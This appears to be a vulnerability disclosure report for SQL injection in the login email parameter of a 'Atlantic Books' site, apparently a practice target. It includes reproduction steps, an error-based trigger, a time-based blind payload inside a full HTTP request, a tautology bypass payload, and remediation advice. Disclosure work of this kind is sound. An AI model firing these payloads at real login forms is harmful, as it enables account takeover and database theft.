<img width="1920" height="934" alt="image" src="https://github.com/user-attachments/assets/37fcc606-43d1-4a84-8d08-1133dc797d9a" />## Title
Atlantic Books - Error-Based and Time-Based Blind SQL Injection in Login (`email` POST Parameter)

## Description
**Affected URL:** https://library.pwnedbox.site/index.php

A SQL Injection vulnerability exists in the `email` POST parameter of the **Login to Atlantic Books** authentication endpoint on `library.pwnedbox.site`. When a user submits login credentials (`action=login`), the application concatenates the `email` parameter directly into a MariaDB `SELECT` query inside `/opt/lampp/htdocs/subdomains/library/index.php` (line `245`) without parameterization or input sanitization. Appending a single quote (`admin@test.com'`) triggers an uncaught `mysqli_sql_exception` syntax error revealing the full filesystem path and query structure, and injecting a time-based blind SQL injection payload (`admin@test.com'XOR(94102*if(now()=sysdate(),sleep(10),0))XOR'Z`) confirms arbitrary SQL execution by delaying the server response by `10,271` milliseconds (`~10.3` seconds).

## Steps to Reproduce
1. Navigate to `https://library.pwnedbox.site/`, click **Login** in the top-right header to open the **Login to Atlantic Books** modal, enter `admin@test.com'` in the **Email Address** field along with any password, and click **Login**.
2. Observe the uncaught MariaDB syntax error (`mysqli_sql_exception`) returned at `https://library.pwnedbox.site/index.php`, exposing `/opt/lampp/htdocs/subdomains/library/index.php` on line `245`.
3. Capture the `POST /index.php` request in Burp Suite Repeater and replace the `email` parameter value with a time-based blind SQL injection payload: `action=login&email=admin%40test.com'XOR(94102%2aif(now()%3dsysdate(),sleep(10),0))XOR'Z&password=erhjtyk`.
4. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `10,271 millis` (`cfOrigin;dur=10232` ms) to return, confirming arbitrary SQL execution on the database backend.

## POC (Proof of Concept)
**Target Endpoint:** `https://library.pwnedbox.site/index.php`

**Error-Based Trigger Input (`email` parameter):**
```text
admin@test.com'
```

**Error Output:**
```text
Fatal error: Uncaught mysqli_sql_exception: You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near 'admin@test.com''' at line 1 in /opt/lampp/htdocs/subdomains/library/index.php:245 Stack trace: #0 /opt/lampp/htdocs/subdomains/library/index.php(245): mysqli_query(Object(mysqli), 'SELECT * FROM a...') #1 {main} thrown in /opt/lampp/htdocs/subdomains/library/index.php on line 245
```

**Time-Based Blind SQLi HTTP Request:**
```http
POST /index.php HTTP/2
Host: library.pwnedbox.site
Cookie: PHPSESSID=fa4a3eafa3afe068ee65a5fb6431bb2
Content-Type: application/x-www-form-urlencoded
Content-Length: 105

action=login&email=admin%40test.com'XOR(94102%2aif(now()%3dsysdate(),sleep(10),0))XOR'Z&password=erhjtyk
```

**Response Timing Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=27,cfOrigin;dur=10232
```
*(Total response time: `10,271` milliseconds)*

**Visual Evidence:**
- **Login to Atlantic Books** modal on `library.pwnedbox.site` submitting `admin@test.com'` in the **Email Address** field.
  <img width="1024" height="513" alt="image" src="https://github.com/user-attachments/assets/19c037a6-bd0f-4a01-8fbc-fffdf9cbb899" /><br><br>

- Browser error response showing `Fatal error: Uncaught mysqli_sql_exception` with stack trace at `/opt/lampp/htdocs/subdomains/library/index.php:245`.
  <img width="1842" height="167" alt="image" src="https://github.com/user-attachments/assets/8637efb3-b913-4064-b6d4-be264bd913d0" /><br><br>

- Burp Suite Repeater sending `POST /index.php` with `sleep(10)` injected into `email` and recording a `10,271 millis` (`10.3s`) server delay.
  <img width="1920" height="934" alt="image" src="https://github.com/user-attachments/assets/4442a8d4-75e8-413d-9925-17cbecc04ac2" /><br>


## Impact
Because untrusted user input in the `email` parameter is interpolated directly into backend SQL queries:
- **Authentication Bypass & Account Takeover:** Attackers can bypass login authentication (e.g., via tautology payloads such as `' OR 1=1 -- -`) to take over customer or administrator accounts on the storefront without valid credentials.
- **Unauthorized Database Exfiltration:** Attackers can enumerate and extract sensitive data from the MariaDB database—including customer email addresses, password hashes, order histories, and backend application tables—using error-based or blind SQL injection techniques.

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor `/opt/lampp/htdocs/subdomains/library/index.php` (line `245`) to use `mysqli_prepare()` or PDO prepared statements with bound parameters (`mysqli_stmt_bind_param($stmt, "s", $email)`) rather than concatenating `$_POST['email']` directly into the SQL query string. 2. **Validate Email Input Format:** Validate `email` using `filter_var($email, FILTER_VALIDATE_EMAIL)` prior to executing database queries.
3. **Disable Verbose Error Reporting in Production:** Set `display_errors = Off` in `php.ini` and catch `mysqli_sql_exception` exceptions gracefully so internal server paths, line numbers, and SQL query fragments are never exposed to users.
